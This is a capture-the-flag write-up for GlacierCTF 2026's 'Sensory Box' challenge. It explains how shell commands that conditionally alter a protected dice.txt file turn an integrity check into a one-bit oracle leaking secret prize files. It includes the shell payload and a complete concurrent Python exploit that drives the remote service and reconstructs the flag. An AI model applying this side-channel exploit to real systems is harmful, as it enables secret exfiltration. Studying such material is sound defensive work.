# Sensory Box

**GlacierCTF 2026**

**Category:** Misc  
**Challenge:** Sensory Box

### Overview

The challenge presents six isolated shell interactions and a final integrity check. Secret prize data is stored outside the individual boxes, while each box contains a `dice.txt` file that must remain unchanged. A normal run ends with a bundle message; altering a protected dice file instead triggers a theft warning.

My goal was to recover the hidden prize without directly printing it through the interactive shell. I found that commands executed inside a box could make the final integrity check depend on a chosen property of the secret. The two possible responses gave me a one-bit information oracle.

The recovery chain is:

```text
Six-round shell challenge
    → inspect secret and integrity-check paths
    → conditionally modify dice.txt using a secret-bit predicate
    → distinguish theft warning from normal bundle response
    → recover each bit through separate remote sessions
    → reconstruct six secret slices
    → concatenate the slices into the flag
```

### Challenge behavior and attack surface

I examined the extracted challenge files in a local directory, represented here as `./handout/`. The handout is not included in this repository.

The challenge uses six secret files with the following naming pattern:

```text
/tmp/prize_slices/prize_01.txt
...
/tmp/prize_slices/prize_06.txt
```

Each round provides a short-lived shell in a box. The corresponding integrity-controlled file is `dice.txt` (for example, `/boxes/box_01/dice.txt`). The challenge subsequently checks whether the dice files were modified.

Two observable outcomes matter:

```text
Hey, thief, give me my dice back!   # integrity check failed
Here is the bundle                  # integrity check passed
```

These strings are not themselves the secret. They are the observable output of a check that can be deliberately influenced by a shell command.

### Turning the integrity check into a bit oracle

I realized I could evaluate a predicate on a secret file and modify `dice.txt` only when the predicate was true. That turned the final integrity check into a yes/no signal without printing the secret directly.

I tested the following predicate for bit 0 of byte 0 in the first slice:

```sh
if python3 -c 'from pathlib import Path;import sys;d=Path("/tmp/prize_slices/prize_01.txt").read_bytes();sys.exit(0 if len(d)>0 and (d[0]&1) else 1)'; then printf F0RK3 >> dice.txt; fi
exit
```

If the selected bit is `1`, the command changes `dice.txt`, and the final integrity check produces the theft warning. If the bit is `0`, the dice file is left untouched, and the normal bundle response is observed.

The generalized predicate is:

```python
bit = (secret_slice[byte_index] >> bit_index) & 1
```

For a selected slice, byte index, and bit index, the corresponding shell logic is equivalent to:

```python
if bit == 1:
    modify_dice_file()
else:
    leave_dice_file_unchanged()
```

The integrity result is therefore an information-disclosure oracle: one remote session can reveal one chosen bit.

### Remote interaction and proof of work

I connected to the challenge service at:

```text
challs.glacierctf.com:13377
```

Each connection required a Google kCTF-style proof of work. I used Google's kCTF proof-of-work helper, `kctf_pow.py`. For reproduction, place `kctf_pow.py` beside `exploit.py` (referenced as `./kctf_pow.py`).

I used a remote wrapper to solve the proof of work, enter the six-round interaction, submit the conditional mutation in the selected round, and interpret the final integrity response. I exited all other rounds without altering their protected dice files.

I confirmed both oracle responses remotely. As an initial test, I queried the eight bits of the first byte independently and recovered ASCII `g` (`0x67`).

### Recovering the six slices

I first determined the length of each secret slice and then queried the individual bits. The recovered lengths and bytes were:

| Slice | Length | Recovered bytes |
| --- | ---: | --- |
| 01 | 7 | `gctf{70` |
| 02 | 7 | `uch_gr4` |
| 03 | 7 | `55_t0uc` |
| 04 | 7 | `H_d1c3_` |
| 05 | 7 | `t0uch_4` |
| 06 | 5 | `t1m3}` |
| **Total** | **40** | **320 bits** |

Because each byte requires eight independent bit observations, the complete flag consists of 320 recoverable bits. I reused the first byte recovered in my initial test instead of querying it again.

I ran a resumable extractor with four concurrent workers and up to 64 new remote connections per batch, saving progress to:

```text
checkpoint.json
```

One query timed out at `S02 B03 BIT4`. I left that bit unresolved rather than treating the timeout as a zero, then recovered it in a later batch. The checkpoint let me resume without repeating completed queries.

### Exploit flow

1. I inspected the local challenge and identified the prize-slice paths and the `dice.txt` integrity check.
2. I tested conditional modifications of `dice.txt` and confirmed both observable responses.
3. I solved the remote proof of work for each session.
4. For each bit, I evaluated a predicate against the selected prize slice and modified `dice.txt` only when the bit was `1`.
5. I exited the remaining shell rounds without modifying their dice files.
6. I interpreted the final response as bit `0` or `1`, recording conclusive observations in a checkpoint.
7. I recovered the slice lengths, reconstructed the bytes using least-significant-bit-first bit positions, and concatenated the six slices.
8. I recovered the flag and submitted it to GlacierCTF.

### Complete exploit

The following is a **consolidated, single-file version** of the extraction workflow. I combined the remote extractor with the socket and proof-of-work interface, so the published solution has one entry point instead of separate internal development scripts. The extraction logic, six-round interaction, concurrency limits, and checkpoint behavior are preserved. The socket/PoW compatibility functions were reconstructed for publication; this consolidated version has not been rerun against the live service.

Save the code as `exploit.py`. Keep the official Google kCTF `kctf_pow.py` in the same directory. The script writes `checkpoint.json`, `recovery_report.json`, and `recovered_flag.txt` alongside itself.

```python
#!/usr/bin/env python3
import concurrent.futures as cf
import json
import re
import shlex
import socket
import threading
import time
import select
import subprocess
import weakref
from pathlib import Path

BASE = Path(__file__).resolve().parent
PILOT = BASE / "pilot_report.json"
STATE = BASE / "checkpoint.json"
REPORT = BASE / "recovery_report.json"
OUTPUT = BASE / "recovered_flag.txt"

HOST = "challs.glacierctf.com"
PORT = 13377
WORKERS = 4
MAX_CONNECTIONS = 64
MAX_SLICE_BYTES = 64
POW_LIMIT = 2

PRINT_LOCK = threading.Lock()

SOLVER = BASE / "kctf_pow.py"
_BUFFERS = weakref.WeakKeyDictionary()


def receive(sock, expected, timeout):
    """Read until any expected marker; preserve trailing bytes per socket."""
    markers = expected if isinstance(expected, (list, tuple)) else [expected]
    if not markers:
        raise ValueError("At least one expected marker is required")
    markers = [m if isinstance(m, bytes) else m.encode() for m in markers]
    buffered = _BUFFERS.setdefault(sock, bytearray())
    deadline = time.monotonic() + timeout

    while True:
        matches = [(buffered.find(marker), len(marker)) for marker in markers]
        matches = [(i, n) for i, n in matches if i >= 0]
        if matches:
            i, n = min(matches)
            end = i + n
            result = bytes(buffered[:end])
            del buffered[:end]
            return result

        remaining = deadline - time.monotonic()
        if remaining <= 0:
            raise TimeoutError("Expected markers not received: " + repr(markers))
        readable, _, _ = select.select([sock], [], [], min(0.5, remaining))
        if not readable:
            continue
        try:
            data = sock.recv(65536)
        except (BlockingIOError, InterruptedError):
            continue
        if not data:
            raise ConnectionError("Socket closed before expected marker: " + repr(markers))
        buffered.extend(data)


def solve_pow(challenge):
    """Use the official Google kCTF solver saved alongside this module."""
    if not SOLVER.is_file():
        raise FileNotFoundError(
            "Official kCTF solver missing: " + str(SOLVER)
        )
    result = subprocess.run(
        ["python3", str(SOLVER), "solve", challenge],
        capture_output=True, text=True, check=True, timeout=180
    )
    lines = [line.strip() for line in result.stdout.splitlines() if line.strip()]
    if not lines:
        raise RuntimeError("Official PoW solver returned no solution")
    return lines[-1]

def log(*args):
    with PRINT_LOCK:
        print(*args, flush=True)

def save(path, data):
    tmp = path.with_suffix(path.suffix + ".tmp")
    tmp.write_text(json.dumps(data, indent=2, sort_keys=True))
    tmp.replace(path)

def load(path, default):
    if not path.exists():
        return default
    return json.loads(path.read_text())

def oracle(kind, slice_no, position=0, bit=0, threshold=0):
    started = time.monotonic()

    if kind == "length":
        condition = f"len(d)>={threshold}"
    else:
        condition = (
            f"len(d)>{position} and "
            f"(d[{position}] & {1 << bit})"
        )

    code = (
        "from pathlib import Path;"
        "import sys;"
        f"d=Path('/tmp/prize_slices/prize_{slice_no:02}.txt').read_bytes();"
        f"sys.exit(0 if ({condition}) else 1)"
    )

    payload = (
        "if python3 -c "
        + shlex.quote(code)
        + "; then printf F0RK3 >> dice.txt; fi\n"
        + "exit\n"
    )

    with socket.create_connection(
        (HOST, PORT), timeout=12
    ) as sock:
        sock.setblocking(False)

        banner = receive(sock, b"Solution?", 20)
        match = re.search(
            rb"solve[ \t]+(s\.[^\r\n \t]+)",
            banner
        )
        if not match:
            raise RuntimeError("PoW challenge missing")

        solution = solve_pow(match.group(1).decode())
        sock.sendall(solution.encode() + b"\n")

        for round_no in range(6):
            response = receive(
                sock,
                [
                    b"GO!",
                    b"incorrect",
                    b"Invalid",
                    b"failed"
                ],
                25
            )

            if b"GO!" not in response:
                raise RuntimeError(
                    "Missing GO: " + repr(response[-180:])
                )

            sock.sendall(
                payload.encode() if round_no == 0
                else b"exit\n"
            )

            receive(
                sock, b"What is your guess?", 18
            )
            sock.sendall(b"0\n")

        response = receive(
            sock,
            [
                b"Hey, thief, give me my dice back!",
                b"Here is the bundle"
            ],
            25
        )

        if b"Hey, thief, give me my dice back!" in response:
            value = 1
        elif b"Here is the bundle" in response:
            value = 0
        else:
            raise RuntimeError("Unknown oracle response")

    return value, round(time.monotonic() - started, 2)

def discover_slice(slice_no, state, budget):
    key = str(slice_no)
    current = state["lengths"].get(key)

    if current is not None:
        return current, 0, []

    low, high = 0, MAX_SLICE_BYTES + 1
    history = state["length_probes"].setdefault(key, {})
    used = 0
    errors = []

    while high - low > 1:
        middle = (low + high) // 2
        probe_key = str(middle)

        if probe_key in history:
            value = history[probe_key]
        else:
            if used >= budget:
                break

            try:
                value, elapsed = oracle(
                    "length", slice_no,
                    threshold=middle
                )
                history[probe_key] = value
                used += 1
                log(
                    f"[LENGTH] S{slice_no:02} "
                    f">={middle}: {value} "
                    f"({elapsed}s)"
                )
            except Exception as exc:
                used += 1
                errors.append(
                    f"S{slice_no:02}: "
                    f"{type(exc).__name__}: {exc}"
                )
                break

        if value:
            low = middle
        else:
            high = middle

    if high - low == 1:
        if low == MAX_SLICE_BYTES:
            errors.append(
                f"S{slice_no:02}: length may exceed configured limit"
            )
            return None, used, errors
        return low, used, errors

    return None, used, errors

def extract_task(task):
    slice_no, position, bit = task
    value, elapsed = oracle(
        "bit", slice_no, position, bit
    )
    return task, value, elapsed

def reconstruct(state):
    lengths = state["lengths"]
    if len(lengths) != 6:
        return None, 0, 0

    total = sum(lengths[str(i)] for i in range(1, 7))
    required = total * 8
    complete = 0
    chunks = []

    for slice_no in range(1, 7):
        chunk = bytearray()
        for position in range(lengths[str(slice_no)]):
            bits = []
            for bit in range(8):
                key = f"{slice_no}:{position}:{bit}"
                if key in state["bits"]:
                    complete += 1
                    bits.append(state["bits"][key])

            if len(bits) == 8:
                chunk.append(
                    sum(value << bit for bit, value in enumerate(bits))
                )
            else:
                chunk.extend(b"?")
        chunks.append(bytes(chunk))

    return chunks, complete, required

def main():
    print("=== f0rk(3); | SENSORY BOX | REMOTE EXTRACTOR ===")
    print("[TARGET] OFFICIAL GLACIERCTF")
    print("[WORKERS]", WORKERS)
    print("[MAX NEW CONNECTIONS]", MAX_CONNECTIONS)
    print("[MAX SLICE BYTES]", MAX_SLICE_BYTES)
    print("[CHECKPOINT]", STATE)
    print("[MODE] BOUNDED / RESUMABLE / REMOTE", flush=True)

    state = load(STATE, {
        "target": f"{HOST}:{PORT}",
        "lengths": {},
        "length_probes": {},
        "bits": {},
        "errors": []
    })

    if state.get("target") != f"{HOST}:{PORT}":
        raise RuntimeError("Checkpoint target mismatch")

    pilot = load(PILOT, {})
    if (
        pilot.get("status") == "GO"
        and pilot.get("recovered_byte") == 103
        and pilot.get("repeated_bit_consistent") is True
    ):
        for bit in range(8):
            key = f"1:0:{bit}"
            value = (103 >> bit) & 1
            if key in state["bits"] and state["bits"][key] != value:
                raise RuntimeError("Pilot/checkpoint conflict")
            state["bits"][key] = value
        log("[PILOT] First byte 'g' reused (8 bits)")
    else:
        log("[PILOT] Not imported; all bits will be queried")

    started = time.monotonic()
    used = 0

    print("\n=== STAGE 1 | SLICE LENGTHS ===", flush=True)

    # Independent length searches run in parallel.
    # Each search remains sequential internally.
    missing = [
        i for i in range(1, 7)
        if str(i) not in state["lengths"]
    ]

    if missing:
        with cf.ThreadPoolExecutor(
            max_workers=min(WORKERS, len(missing))
        ) as pool:
            futures = {
                pool.submit(
                    discover_slice, i, state,
                    MAX_SLICE_BYTES.bit_length() + 2
                ): i
                for i in missing
            }

            for future in cf.as_completed(futures):
                slice_no = futures[future]
                try:
                    length, consumed, errors = future.result()
                    used += consumed
                    state["errors"].extend(errors)

                    if length is not None:
                        state["lengths"][str(slice_no)] = length
                        log(
                            f"[SLICE {slice_no:02}] "
                            f"SIZE={length}"
                        )
                    else:
                        log(
                            f"[SLICE {slice_no:02}] "
                            "HOLD — length unresolved"
                        )
                except Exception as exc:
                    state["errors"].append(
                        f"length S{slice_no}: {exc}"
                    )
                save(STATE, state)

    if len(state["lengths"]) != 6:
        log("[HOLD] Not all slice lengths confirmed")
        log("[CHECKPOINT]", STATE)
        return

    print("\n=== STAGE 2 | REMOTE BIT EXTRACTION ===")

    tasks = []
    for slice_no in range(1, 7):
        for position in range(
            state["lengths"][str(slice_no)]
        ):
            for bit in range(8):
                key = f"{slice_no}:{position}:{bit}"
                if key not in state["bits"]:
                    tasks.append((slice_no, position, bit))

    remaining_budget = max(0, MAX_CONNECTIONS - used)
    batch = tasks[:remaining_budget]

    log("[BITS REMAINING]", len(tasks))
    log("[THIS BATCH]", len(batch))
    log("[LENGTH QUERIES THIS RUN]", used)

    with cf.ThreadPoolExecutor(
        max_workers=WORKERS
    ) as pool:
        futures = {
            pool.submit(extract_task, task): task
            for task in batch
        }

        for index, future in enumerate(
            cf.as_completed(futures), 1
        ):
            task = futures[future]
            slice_no, position, bit = task
            key = f"{slice_no}:{position}:{bit}"

            try:
                _, value, elapsed = future.result()
                state["bits"][key] = value
                log(
                    f"[{index}/{len(batch)}] "
                    f"S{slice_no:02} B{position:02} "
                    f"BIT{bit}={value} "
                    f"({elapsed}s)"
                )
            except Exception as exc:
                error = (
                    f"{key}: {type(exc).__name__}: {exc}"
                )
                state["errors"].append(error)
                log("[ERROR]", error)

            save(STATE, state)

    chunks, complete, required = reconstruct(state)
    elapsed = round(time.monotonic() - started, 2)

    print("\n=== STAGE 3 | RECOVERY STATUS ===")
    print("[BITS]", complete, "/", required)
    print("[ELAPSED]", elapsed, "s")
    print("[CHECKPOINT]", STATE)

    if chunks is not None:
        for i, chunk in enumerate(chunks, 1):
            print(f"[SLICE {i:02}]", repr(chunk))

    recovered = b"".join(chunks) if chunks else None
    finished = (
        recovered is not None
        and complete == required
    )

    status = "HOLD"
    if finished:
        try:
            candidate = recovered.decode("ascii")
        except UnicodeDecodeError:
            candidate = None

        if (
            candidate is not None
            and candidate.startswith("gctf{")
            and candidate.endswith("}")
        ):
            status = "RECOVERED"
            OUTPUT.write_text(candidate + "\n")
            print("[FLAG]", candidate)
            print("[OUTPUT]", OUTPUT)
        else:
            status = "REVIEW"
            print(
                "[WARNING] Complete extraction does not "
                "match expected flag structure"
            )

    report = {
        "target": f"{HOST}:{PORT}",
        "workers": WORKERS,
        "lengths": state["lengths"],
        "bits_complete": complete,
        "bits_required": required,
        "queries_this_run": used + len(batch),
        "elapsed_seconds": elapsed,
        "errors_total": len(state["errors"]),
        "recent_errors": state["errors"][-10:],
        "status": status,
        "recovered_flag": (
            recovered.decode("ascii", errors="replace")
            if finished else None
        )
    }
    save(REPORT, report)

    print("[REPORT]", REPORT)
    print("STATUS:", status)

    if status == "HOLD":
        print("[NEXT] Rerun same command to resume")
    elif status == "RECOVERED":
        print("[NEXT] Recovery complete")
    else:
        print("[NEXT] Inspect inconsistencies")

    print("=== EXTRACTION COMPLETE ===")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\nSTATUS: HOLD | Interrupted")
    except Exception as exc:
        print(
            "STATUS: BLOCKED |",
            type(exc).__name__,
            str(exc),
            flush=True
        )
```

Run it in the challenge environment:

```bash
python3 -u exploit.py
```

Each invocation makes at most 64 new connections, with four concurrent workers. It discovers the six slice lengths, queries individual bits, and preserves completed observations in `checkpoint.json`. Running the same command again resumes an incomplete extraction. The optional `pilot_report.json` can reuse a previously verified first byte, but is not necessary. As with any remote exploit, reproduction requires the original challenge service to be reachable and the official PoW solver to be available.

The final recovery output showed:

```text
[BITS] 320 / 320
[SLICE 01] b'gctf{70'
[SLICE 02] b'uch_gr4'
[SLICE 03] b'55_t0uc'
[SLICE 04] b'H_d1c3_'
[SLICE 05] b't0uch_4'
[SLICE 06] b't1m3}'
```

After resuming from 99 recovered bits, I completed four waves that added 64, 64, 64, and 29 bits, without new errors. Concatenating the six slices gave the 40-byte flag below.

### Flag

```text
gctf{70uch_gr455_t0ucH_d1c3_t0uch_4t1m3}
```

I reconstructed the 40-byte flag from the 320 observed bits and submitted it successfully.

### Takeaway

The flaw was not a direct read of the prize but a secret-dependent side channel in the integrity check. By making `dice.txt` change only when a chosen secret bit was set, I turned its pass/fail response into a one-bit oracle and recovered the 40-byte flag across repeated sessions. Proof of work increased the cost of extraction, but batching, retries, and checkpoints made the recovery manageable.

The general lesson is that integrity checks must not expose distinguishable outcomes when untrusted code can condition their inputs on secret data. Otherwise, a binary pass/fail signal can become a powerful exfiltration channel.
